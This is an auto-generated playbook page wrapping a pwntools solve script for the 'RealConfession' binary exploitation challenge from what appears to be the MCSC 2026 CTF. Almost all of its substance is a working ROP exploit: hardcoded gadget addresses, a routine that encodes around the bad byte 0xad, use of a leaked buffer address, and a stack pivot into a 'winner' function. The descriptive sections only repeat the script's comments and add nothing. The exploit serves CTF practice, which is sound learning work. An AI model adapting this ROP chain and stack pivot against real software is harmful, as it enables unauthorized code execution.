# OGsolve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6C036CF0FDA445C7`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: pwn/RealConfession/OGsolve.py
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/RealConfession/OGsolve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Attach gdb with breakpoint at vuln rest of your code follows... debug

## Concept

Attach gdb with breakpoint at vuln rest of your code follows... debug

## Objective

Use the documented OGsolve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- OGsolve
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

Attach gdb with breakpoint at vuln rest of your code follows... debug

**Expected:** The script's inputs and assumptions match the target.

### exploitation: OGsolve

Run the documented OGsolve script with challenge-specific values.

```python
from pwn import *

p = process('./real_confession')

# Attach gdb with breakpoint at vuln
"""gdb.attach(p, '''
    init-pwndbg
    start
     
    
    
''')
"""

# rest of your code follows...

# debug
elf = ELF('./real_confession')
context.binary = elf
context.log_level = 'debug'
rop = ROP(elf)
winner = 0x4012c8
pop_rbp = rop.find_gadget(["pop rbp", "ret"])[0]
pop_rcx_addb_rcx_bpl = 0x4011d1  # pop rcx; add byte ptr [rcx], bpl; pop rbx; ret
xchg_rsp_rbp = 0x4011cd  # hardcoded address for 'xchg rbp, rsp ; ret' gadget
pop_rdi_rsi = rop.find_gadget(['pop rdi', 'pop rsi', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
ret=rop.find_gadget(['ret'])[0]
def find_good_add_key(byte):
	for k in range(1, 256):
		enc = byte - k
		if enc == 0 or enc in [0xad]:  # bad chars
			continue
		return k, enc
	return None, None

def patch_payload(payload):
	"""
	Patches the given payload by replacing every occurrence of the byte 0xad with an alternative value
	determined by the find_good_add_key function.

	Args:
		payload (bytes): The original payload to be patched.

	Returns:
		bytes: The patched payload with all 0xad bytes replaced as specified.

	Line-by-line comments:
		1. Convert the input payload to a mutable bytearray for in-place modification.
		2. Iterate over each byte and its index in the payload.
		3. Check if the current byte is 0xad (the byte to be patched).
		4. If so, call find_good_add_key with 0xad to get a suitable replacement key and encoded value.
		5. If a valid key is found, replace the current byte with the encoded value.
		6. After processing, convert the bytearray back to bytes and return the patched payload.
	"""
	payload = bytearray(payload)
	for i, b in enumerate(payload):
		if b == 0xad:
			key, enc = find_good_add_key(0xad)
			if key is not None:
				payload[i] = enc
	return bytes(payload)

key,enc = find_good_add_key(0xad)  # 0x26 is the byte we want to encode
print("Key for 0xad in hex repeated to fill 64 bytes like keykeykey...:", hex(key))

line = p.recvline().strip()
if b'We tried to patch the things but l34ks n3v3r li3s' in line:
	rbp_addr = int(line.split(b': ')[-1], 16)
else: 
	raise ValueError(f"Could not parse buffer address from: {line}")

buff_addr = rbp_addr - 64
print(f"buffer address: {hex(buff_addr)}")

payload = p64(pop_rbp) + p64(0x1) + p64(pop_rcx_addb_rcx_bpl) + p64(buff_addr+42) + p64(pop_rdi_rsi) + p64(0xdeadbeaf) + p64(0xcafebabe)  +p64(winner)

print("Payload before patching:", payload)
print("simple print ", p64(0x1337dead).index(b'\xad'))

payload = patch_payload(payload)

print("Payload after patching :", payload)

payload += p64(buff_addr)  # address of our controlled buffer
payload += p64(xchg_rsp_rbp)  # switch the controlled rbp (our buffer) with rsp

p.recvuntil(b'Enter Your feeling, dont panic, no one will see what you wrote : ')
p.sendline(payload)  # send the payload	

print(p.recvall())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `pwn/RealConfession/OGsolve.py`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/RealConfession/OGsolve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
